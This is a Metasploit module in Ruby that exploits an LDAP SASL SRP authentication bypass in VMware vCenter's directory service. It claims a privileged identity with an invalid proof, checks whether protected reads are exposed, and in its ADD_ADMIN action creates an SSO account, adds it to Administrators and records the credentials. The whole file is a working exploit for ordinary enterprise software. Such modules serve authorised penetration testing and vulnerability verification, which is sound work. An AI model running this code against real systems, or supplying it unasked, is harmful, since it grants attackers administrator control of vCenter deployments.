# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'net/ldap'
require 'net/ldap/dn'
require 'rex/proto/ldap/sasl_srp'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::LDAP
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  class DirectoryError < Rex::RuntimeError; end
  class CleanupConnectionError < DirectoryError; end

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'VMware vCenter Server LDAP SASL Authentication Bypass (CVE-2026-123903)',
        'Description' => %q{
          This module exploits a failed LDAP SASL SRP bind that leaves the claimed
          identity's access information on a vmdir connection. A read-only proof
          compares protected directory reads before and after an invalid SRP proof.
          The ADD_ADMIN action creates an SSO account and adds it to Administrators.
          DELETE_CREDS removes that account after verification and skips credential
          database storage. ADD_ADMIN sends the new password during account creation
          and verification. Use SSL true and RPORT 636 for LDAPS; the current LDAP
          client encrypts the connection without verifying the server certificate.
          VMware fixes the affected vCenter branches in 8.0 U3m, 9.0.2.0300, and 9.1.2.
        },
        'Author' => [
          'mochazz', # Vulnerability discovery
          'Qi Qin', # Independent vulnerability discovery
          'VulTeam', # Independent vulnerability discovery
          'XGTP', # Independent vulnerability discovery
          'dinosn', # Public PoC
          'bwatters-r7' # Module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-123903'],
          ['URL', 'https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/39626'],
          ['URL', 'https://github.com/dinosn/CVE-2026-123903/tree/05b907aea84ea7179dbda772a009e255bbc11a43']
        ],
        'DisclosureDate' => '2026-11-24',
        'Actions' => [
          ['PROVE', { 'Description' => 'Verify elevated directory access after a rejected SASL bind' }],
          ['ADD_ADMIN', { 'Description' => 'Create and verify an SSO administrator account' }]
        ],
        'DefaultAction' => 'PROVE',
        'DefaultOptions' => { 'RPORT' => 389, 'SSL' => false },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES, ACCOUNT_LOCKOUTS],
          'Reliability' => [REPEATABLE_SESSION]
        }
      )
    )

    register_options([
      OptString.new('CLAIM_UPN', [true, 'Existing privileged SSO principal to claim without a password', 'administrator@vsphere.local']),
      OptString.new('BASE_DN', [false, 'Directory naming context; discovered from root DSE when omitted']),
      OptString.new('NEW_USERNAME', [false, 'SSO username to create; generated when omitted'], conditions: ['ACTION', '==', 'ADD_ADMIN']),
      OptString.new('NEW_PASSWORD', [false, 'Password for the new SSO account; generated when omitted'], conditions: ['ACTION', '==', 'ADD_ADMIN']),
      OptBool.new('DELETE_CREDS', [true, 'Remove the newly created SSO administrator after verification; skip credential database storage', false], conditions: ['ACTION', '==', 'ADD_ADMIN'])
    ])
    # This workflow always begins anonymously; ordinary LDAP authentication and
    # signing would change the connection state being tested.
    deregister_options('LDAPDomain', 'LDAPUsername', 'LDAPPassword', 'LDAP::Auth', 'LDAP::Signing', 'LDAP::CertFile', 'LDAP::Rhostname', 'LDAP::KrbOfferedEncryptionTypes', 'LDAP::Krb5Ccname', 'DomainControllerRhost')
  end

  def check
    with_bypass { |_ldap, result| result[:check] }
  rescue Rex::ConnectionError, Rex::TimeoutError, Timeout::Error, IOError, SystemCallError, OpenSSL::SSL::SSLError, Net::LDAP::Error, Rex::Proto::LDAP::SaslSrp::Error, DirectoryError => e
    elog('vmdir LDAP SASL check failed', error: e)
    Exploit::CheckCode::Unknown("LDAP SASL check failed: #{e.message}")
  end

  def run
    with_bypass do |ldap, result|
      unless result[:check] == Exploit::CheckCode::Vulnerable
        fail_with(Failure::NotVulnerable, result[:check].reason)
      end

      print_good(result[:check].reason)
      evidence = result.slice(:base_dn, :claim, :bind_code, :baseline, :after)
      path = store_loot('vmware.vmdir.ldap_sasl', 'application/json', rhost, evidence.to_json, 'vmdir_ldap_sasl.json', 'Verified vmdir LDAP SASL authentication bypass')
      print_good("Saved authentication evidence to #{path}")
      report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: result[:check].reason)
      add_admin(ldap, result) if action.name == 'ADD_ADMIN'
    end
  rescue Rex::ConnectionError, Rex::TimeoutError, Timeout::Error, IOError, SystemCallError, OpenSSL::SSL::SSLError => e
    elog('vmdir LDAP connection failed', error: e)
    fail_with(Failure::Unreachable, "LDAP connection failed: #{e.message}")
  rescue Net::LDAP::Error, Rex::Proto::LDAP::SaslSrp::Error, DirectoryError => e
    elog('vmdir LDAP action failed', error: e)
    fail_with(Failure::UnexpectedReply, "LDAP action failed: #{e.message}")
  end

  def with_directory(auth: { method: :anonymous }, &)
    opts = ldap_connect_opts(rhost, rport, datastore['LDAP::ConnectTimeout'], ssl: ssl, opts: { proxies: datastore['Proxies'] })
    ldap_open(opts.merge(auth: auth), &)
  end

  def with_bypass
    result = nil
    with_directory do |ldap|
      result = directory_context(ldap)
      return yield(ldap, result) if result[:check]

      result[:baseline] = directory_snapshot(ldap, result)
    end

    # A separate open connection prevents a later search from silently rebinding
    # anonymously and clearing the access information left by the failed bind.
    with_directory do |ldap|
      challenge_seen = false
      ldap.bind(
        method: :sasl,
        mechanism: 'SRP',
        initial_credential: Rex::Proto::LDAP::SaslSrp.initial_response(username: result[:claim]),
        challenge_response: proc do |credentials|
          raise DirectoryError, 'The server requested an unexpected additional SRP proof' if challenge_seen

          challenge_seen = true
          challenge = Rex::Proto::LDAP::SaslSrp.parse_challenge(credentials)
          Rex::Proto::LDAP::SaslSrp.proof_response(challenge: challenge, proof: "\x00".b * 20)
        end
      )
      result[:bind_code] = ldap.get_operation_result.code
      unless challenge_seen && result[:bind_code] == Net::LDAP::ResultCodeInvalidCredentials
        result[:check] = Exploit::CheckCode::Unknown("LDAP SRP did not reach the expected invalid-proof result (code #{result[:bind_code]}); verify CLAIM_UPN")
        return yield(ldap, result)
      end

      result[:after] = directory_snapshot(ldap, result)
      if elevated_read?(result[:baseline], result[:after])
        result[:check] = Exploit::CheckCode::Vulnerable("A rejected SASL bind as #{result[:claim]} exposed protected vmdir data on the same connection")
      else
        result[:check] = Exploit::CheckCode::Safe("SRP rejected the proof as #{result[:claim]} without increasing directory access; the target may be patched or CLAIM_UPN may lack privileges")
      end
      yield ldap, result
    end
  end

  def directory_context(ldap)
    root = ldap.search(base: '', scope: Net::LDAP::SearchScope_BaseObject, attributes: %w[namingContexts supportedSASLMechanisms vendorName], ignore_server_caps: true)&.first
    raise DirectoryError, 'The LDAP root DSE could not be read' unless root

    # vCenter 8.0.2.00400 returns one value, "GSSAPI SRP", rather than separate
    # LDAP attribute values for each supported mechanism.
    mechanisms = root[:supportedsaslmechanisms].flat_map(&:split)
    unless mechanisms.include?('SRP')
      return { check: Exploit::CheckCode::Safe('The directory does not advertise the SRP SASL mechanism') }
    end

    vendor = root[:vendorname].join(' ').downcase
    if !vendor.empty? && !vendor.include?('vmware') && !vendor.include?('lightwave')
      return { check: Exploit::CheckCode::Safe('The LDAP vendor is not VMware or Lightwave') }
    end

    claim = datastore['CLAIM_UPN']
    realm = claim.split('@', 2)[1]
    raise DirectoryError, 'CLAIM_UPN must include the SSO domain, for example administrator@vsphere.local' if realm.blank?

    expected_dn = realm.split('.').map { |label| "dc=#{Net::LDAP::DN.escape(label)}" }.join(',')
    base = datastore['BASE_DN'].presence || root[:namingcontexts].find { |entry| entry.casecmp?(expected_dn) }
    raise DirectoryError, 'The SSO naming context was not found; set BASE_DN explicitly' unless base

    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'ldaps' : 'ldap', info: 'VMware Directory Service SASL SRP')
    { base_dn: base, claim: claim, realm: realm, group_dn: "cn=Administrators,cn=Builtin,#{base}" }
  end

  def directory_search(ldap, base:, attributes:, scope: Net::LDAP::SearchScope_BaseObject, filter: Net::LDAP::Filter.present('objectClass'))
    entries = ldap.search(base: base, scope: scope, filter: filter, attributes: attributes, ignore_server_caps: true)
    code = ldap.get_operation_result.code
    allowed = [Net::LDAP::ResultCodeSuccess, Net::LDAP::ResultCodeNoSuchObject, Net::LDAP::ResultCodeInsufficientAccessRights]
    raise DirectoryError, "Directory search of #{base} failed with LDAP result #{code}" unless allowed.include?(code)

    { code: code, entries: entries || [] }
  end

  def directory_snapshot(ldap, context)
    group = directory_search(ldap, base: context[:group_dn], attributes: ['member'])
    # The ACL is a protected, non-credential attribute. Inspecting its actual
    # returned bytes avoids treating a successful but filtered search as proof.
    admin = directory_search(ldap, base: "cn=Users,#{context[:base_dn]}", scope: Net::LDAP::SearchScope_WholeSubtree,
                                   filter: Net::LDAP::Filter.eq('userPrincipalName', context[:claim]), attributes: ['nTSecurityDescriptor'])
    {
      group_code: group[:code], group_entries: group[:entries].length,
      members: group[:entries].flat_map { |entry| entry[:member] }.sort,
      admin_code: admin[:code],
      security_descriptors: admin[:entries].count { |entry| entry[:ntsecuritydescriptor].any? { |value| !value.empty? } }
    }
  end

  def elevated_read?(baseline, after)
    (after[:group_code] == Net::LDAP::ResultCodeSuccess &&
      (after[:group_entries] > baseline[:group_entries] || (after[:members] - baseline[:members]).any?)) ||
      (after[:admin_code] == Net::LDAP::ResultCodeSuccess && after[:security_descriptors] > baseline[:security_descriptors])
  end

  def add_admin(ldap, context)
    username = datastore['NEW_USERNAME'].presence || Faker::Internet.username(specifier: 12..18, separators: ['.'])
    # vCenter 8.0.2.00400's default SSO policy permits at most 20 characters.
    password = datastore['NEW_PASSWORD'].presence || "#{Rex::Text.rand_text_alpha_upper(4)}#{Rex::Text.rand_text_alpha_lower(4)}#{Rex::Text.rand_text_numeric(4)}!#{Rex::Text.rand_text_alphanumeric(7)}"
    principal = "#{username}@#{context[:realm]}"
    user_dn = "cn=#{Net::LDAP::DN.escape(username)},cn=Users,#{context[:base_dn]}"
    existing = directory_search(ldap, base: context[:base_dn], scope: Net::LDAP::SearchScope_WholeSubtree,
                                      filter: Net::LDAP::Filter.eq('sAMAccountName', username) | Net::LDAP::Filter.eq('userPrincipalName', principal), attributes: ['1.1'])
    fail_with(Failure::BadConfig, "SSO account #{principal} already exists") unless existing[:code] == Net::LDAP::ResultCodeSuccess && existing[:entries].empty?

    # The marker is committed with the LDAP Add, so a lost Add response can be
    # reconciled without claiming another account that later occupies this DN.
    account = { dn: user_dn, marker: Rex::Text.rand_text_alphanumeric(32) }
    attributes = {
      'objectClass' => %w[top person organizationalPerson user],
      'cn' => username, 'sn' => Faker::Name.last_name,
      'sAMAccountName' => username, 'userPrincipalName' => principal, 'userPassword' => password,
      'description' => account[:marker]
    }
    created = complete = creation_pending = membership_attempted = false
    cleanup_succeeded = nil
    begin
      print_status("Creating SSO account #{principal}")
      creation_pending = true
      added = ldap.add(dn: user_dn, attributes: attributes)
      creation_pending = false
      fail_ldap(ldap, 'Create SSO account') unless added
      created = true
      unless account_state(ldap, account) == :owned
        fail_with(Failure::UnexpectedReply, 'The created SSO account could not be identified in the directory read-back')
      end
      record_created_credential(principal, password, Metasploit::Model::Login::Status::UNTRIED, "Created #{user_dn} through the failed SASL bind")

      membership_attempted = true
      fail_ldap(ldap, 'Add SSO account to Administrators') unless ldap.add_attribute(context[:group_dn], 'member', user_dn)
      unless administrators_member?(ldap, context[:group_dn], user_dn)
        fail_with(Failure::UnexpectedReply, 'The created account was not present in the Administrators group read-back')
      end

      # Verify the new password on another connection so the privileged failed-bind
      # connection remains available for cleanup.
      with_directory(auth: { method: :simple, username: user_dn, password: password }) do |login|
        fail_ldap(login, 'Verify new SSO credentials') unless login.get_operation_result.code == Net::LDAP::ResultCodeSuccess
      end
      record_created_credential(principal, password, Metasploit::Model::Login::Status::SUCCESSFUL, 'Password bind and Administrators membership verified')
      complete = true
      print_good("Verified SSO administrator #{principal}:#{password}") unless datastore['DELETE_CREDS']
      print_good('Verified the temporary SSO administrator account') if datastore['DELETE_CREDS']
    ensure
      if (created || creation_pending) && (datastore['DELETE_CREDS'] || !complete)
        # An interrupted operation may have committed before its reply was lost.
        # Reconcile on a fresh connection even when the account Add was acknowledged.
        cleanup_succeeded = cleanup_created_account(ldap, context, account, membership_attempted, reconnect: !complete)
      end
    end

    # This is outside ensure so a failed rollback cannot replace the original
    # provisioning exception. Cleanup itself must never call fail_with.
    if datastore['DELETE_CREDS'] && !cleanup_succeeded
      fail_with(Failure::UnexpectedReply, "SSO administrator verification succeeded, but cleanup of #{user_dn} was not confirmed; manual cleanup is required")
    end
  end

  def record_created_credential(principal, password, status, proof)
    return if datastore['DELETE_CREDS']

    database_active = active_db?
    login = create_credential_and_login(
      address: rhost, port: rport, protocol: 'tcp', service_name: ssl ? 'ldaps' : 'ldap', workspace_id: myworkspace_id,
      origin_type: :service, module_fullname: fullname, username: principal, private_data: password, private_type: :password,
      status: status, last_attempted_at: Time.now, proof: proof
    )
    print_warning("Credential storage returned no login record for #{principal} (#{status}); check the Framework database") if database_active && login.nil?
    login
  end

  def fail_ldap(ldap, operation)
    result = ldap.get_operation_result
    vprint_error("#{operation} diagnostic: #{result.error_message}") if result.error_message.present?
    message = "#{operation} failed: #{result.message} (#{result.code})"
    case result.code
    when Net::LDAP::ResultCodeInsufficientAccessRights, Net::LDAP::ResultCodeInvalidCredentials
      fail_with(Failure::NoAccess, message)
    when Net::LDAP::ResultCodeEntryAlreadyExists, Net::LDAP::ResultCodeConstraintViolation
      fail_with(Failure::BadConfig, message)
    else
      fail_with(Failure::UnexpectedReply, message)
    end
  end

  def account_state(ldap, account)
    result = directory_search(ldap, base: account[:dn], attributes: %w[description objectGUID])
    return :absent if result[:code] == Net::LDAP::ResultCodeNoSuchObject

    unless result[:code] == Net::LDAP::ResultCodeSuccess && result[:entries].length == 1
      raise DirectoryError, "Ownership of #{account[:dn]} could not be read"
    end

    entry = result[:entries].first
    guid = entry[:objectguid].first.presence
    return :different unless guid && entry[:description].include?(account[:marker]) && (!account[:object_guid] || account[:object_guid] == guid)

    # vmdir's objectGUID is a server-generated, non-user-modifiable attribute.
    # Retain it in addition to the Add marker to detect a recreated entry.
    account[:object_guid] ||= guid
    :owned
  end

  def administrators_member?(ldap, group_dn, user_dn)
    result = directory_search(ldap, base: group_dn, attributes: ['member'])
    unless result[:code] == Net::LDAP::ResultCodeSuccess && result[:entries].length == 1
      raise DirectoryError, "Administrators membership for #{user_dn} could not be read"
    end

    result[:entries].first[:member].any? { |member| member.casecmp?(user_dn) }
  end

  def cleanup_created_account(ldap, context, account, membership_attempted, reconnect: false)
    unless reconnect
      begin
        return remove_created_account(ldap, context[:group_dn], account, membership_attempted)
      rescue Rex::ConnectionError, Rex::TimeoutError, Timeout::Error, IOError, SystemCallError, OpenSSL::SSL::SSLError, Net::LDAP::Error, CleanupConnectionError => e
        elog("Cleanup of #{account[:dn]} was interrupted", error: e)
        vprint_warning("Cleanup of #{account[:dn]} was interrupted: #{e.message}; retrying on a fresh connection")
      end
    end

    # Retry interrupted teardown once. Ordinary LDAP failures and ownership
    # mismatches return false above and must not be overridden by reconnecting.
    vprint_status("Reconnecting to reconcile the interrupted provisioning or cleanup of #{account[:dn]}")
    with_bypass do |recovery, result|
      unless result[:check] == Exploit::CheckCode::Vulnerable && result[:base_dn].casecmp?(context[:base_dn])
        raise DirectoryError, 'A privileged connection to the original naming context could not be recovered'
      end

      remove_created_account(recovery, context[:group_dn], account, membership_attempted)
    end
  rescue Rex::ConnectionError, Rex::TimeoutError, Timeout::Error, IOError, SystemCallError, OpenSSL::SSL::SSLError, Net::LDAP::Error, Rex::Proto::LDAP::SaslSrp::Error, DirectoryError => e
    elog("Cleanup of #{account[:dn]} failed", error: e)
    print_warning("Cleanup of #{account[:dn]} failed: #{e.message}; manual cleanup is required")
    false
  end

  def remove_created_account(ldap, group_dn, account, membership_attempted)
    user_dn = account[:dn]
    state = account_state(ldap, account)
    if state == :different
      print_warning("Cleanup of #{user_dn} stopped because the directory entry no longer matches the created account; manual cleanup is required")
      return false
    end

    membership_removed = true
    if membership_attempted && state == :owned
      membership_removed = cleanup_operation(ldap, "Remove #{user_dn} from Administrators", [Net::LDAP::ResultCodeNoSuchAttribute]) do
        ldap.modify(dn: group_dn, operations: [[:delete, 'member', user_dn]])
      end
    end

    # Recheck ownership after modifying the group, before deleting the entry.
    state = account_state(ldap, account) if state == :owned
    if state == :different
      print_warning("Deletion of #{user_dn} stopped because the directory entry changed during cleanup; manual cleanup is required")
      return false
    end
    deleted = state == :absent || cleanup_operation(ldap, "Delete #{user_dn}", [Net::LDAP::ResultCodeNoSuchObject]) { ldap.delete(dn: user_dn) }
    return false unless membership_removed && deleted

    if account_state(ldap, account) != :absent || (membership_attempted && administrators_member?(ldap, group_dn, user_dn))
      print_warning("Cleanup of #{user_dn} could not be confirmed by directory read-back; manual cleanup is required")
      return false
    end

    true
  end

  def cleanup_operation(ldap, description, harmless_codes)
    success = yield
    result = ldap.get_operation_result
    if success || harmless_codes.include?(result.code)
      vprint_good("#{description} completed")
      true
    else
      print_warning("#{description} failed: #{result.message} (#{result.code}); manual cleanup is required")
      false
    end
  rescue Rex::ConnectionError, Rex::TimeoutError, Timeout::Error, IOError, SystemCallError, OpenSSL::SSL::SSLError, Net::LDAP::Error => e
    elog("#{description} failed", error: e)
    raise CleanupConnectionError, "#{description} failed: #{e.message}"
  end
end
